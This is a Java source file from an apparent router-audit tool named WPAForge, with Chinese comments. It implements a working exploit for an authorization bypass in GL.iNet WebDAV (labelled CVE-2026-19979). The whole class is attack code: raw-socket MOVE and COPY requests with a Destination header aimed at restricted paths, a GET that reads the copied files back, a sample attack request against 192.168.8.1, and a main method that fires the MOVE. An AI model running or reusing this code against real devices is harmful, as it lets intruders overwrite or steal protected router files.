package io.github.wlmosv_png.wpaforge.audit;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.charset.StandardCharsets;

/**
 * GL.iNet WebDAV 目标路径认证绕过（CVE-2026-19979）。
 *
 * <h3>漏洞点<\/h3>
 * WebDAV 的 COPY/MOVE 同时涉及两个资源：请求 URI（源）与 {@code Destination} 头（目标）。
 * GL.iNet 固件对**源**做了授权检查，却**没对 Destination 再做一遍**。于是把
 * 源放在有权限的公开共享里、目标指向受限路径，就能越权把文件移动/拷贝到不该去的地方
 * （或从受限路径拷到公开共享再 GET 走）。
 *
 * <p>典型 PoC 请求（来自公开分析）：
 * <pre>
 *   MOVE /public-share/document.txt HTTP\/1.1
 *   Host: 192.168.8.1
 *   Destination: http:\/\/192.168.8.1\/restricted\/sensitive-config\/document.txt
 *   Overwrite: T
 * <\/pre>
 *
 * <p>用裸 socket 发 HTTP，因为 {@link java.net.HttpURLConnection} 不允许任意方法（MOVE\/COPY）。
 */
public final class GlinetWebdav {

    private GlinetWebdav() {}

    public static final class Res {
        public int status;          // HTTP 状态码；-1 表示连接失败
        public String body = "";
        public String raw = "";
    }

    /** MOVE 源 → 目标（Destination 头填目标 URL）。 */
    public static Res move(String host, int port, String srcPath, String destUrl) {
        return dav(host, port, "MOVE", srcPath, destUrl, null);
    }

    /** COPY 源 → 目标。 */
    public static Res copy(String host, int port, String srcPath, String destUrl) {
        return dav(host, port, "COPY", srcPath, destUrl, null);
    }

    /** 普通 GET，用于把拷到公开共享里的文件读回来。 */
    public static Res get(String host, int port, String path) {
        return dav(host, port, "GET", path, null, null);
    }

    /** 裸 HTTP/1.1 请求（支持 MOVE\/COPY 这类任意方法 + Destination 头）。 */
    public static Res dav(String host, int port, String method, String path,
                          String destination, String body) {
        Res r = new Res();
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress(host, port), 8000);
            s.setSoTimeout(8000);
            String destUrl = destination;
            if (destUrl == null && path == null) { r.status = -1; return r; }
            StringBuilder sb = new StringBuilder();
            sb.append(method).append(' ').append(path == null ? "/" : path).append(" HTTP/1.1\r\n");
            sb.append("Host: ").append(host).append("\r\n");
            sb.append("User-Agent: ").append("WPAForge-DAV/1.0").append("\r\n");
            if (destUrl != null) {
                sb.append("Destination: ").append(destUrl).append("\r\n");
                sb.append("Overwrite: T\r\n");
            }
            if (body != null) {
                byte[] bb = body.getBytes(StandardCharsets.UTF_8);
                sb.append("Content-Length: ").append(bb.length).append("\r\n");
            }
            sb.append("Connection: close\r\n\r\n");
            if (body != null) sb.append(body);
            OutputStream os = s.getOutputStream();
            os.write(sb.toString().getBytes(StandardCharsets.ISO_8859_1));
            os.flush();

            InputStream is = s.getInputStream();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] b = new byte[4096];
            int n;
            while ((n = is.read(b)) > 0) bos.write(b, 0, n);
            String all = new String(bos.toByteArray(), StandardCharsets.ISO_8859_1);
            r.raw = all;
            int sp = all.indexOf(' ');
            if (sp >= 0 && all.length() >= sp + 4) {
                try { r.status = Integer.parseInt(all.substring(sp + 1, sp + 4).trim()); }
                catch (Exception e) { r.status = -1; }
            }
            int hb = all.indexOf("\r\n\r\n");
            if (hb >= 0) r.body = all.substring(hb + 4);
        } catch (Exception e) {
            r.status = -1;
            r.body = "";
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
        return r;
    }

    // 桌面自测（带 mock）：args = host port src dest
    public static void main(String[] a) {
        if (a.length < 4) { System.out.println("usage: host port src dest"); return; }
        Res m = move(a[0], Integer.parseInt(a[1]), a[2], "http://" + a[0] + a[3]);
        System.out.println("MOVE status=" + m.status + " body=" + m.body.trim());
    }
}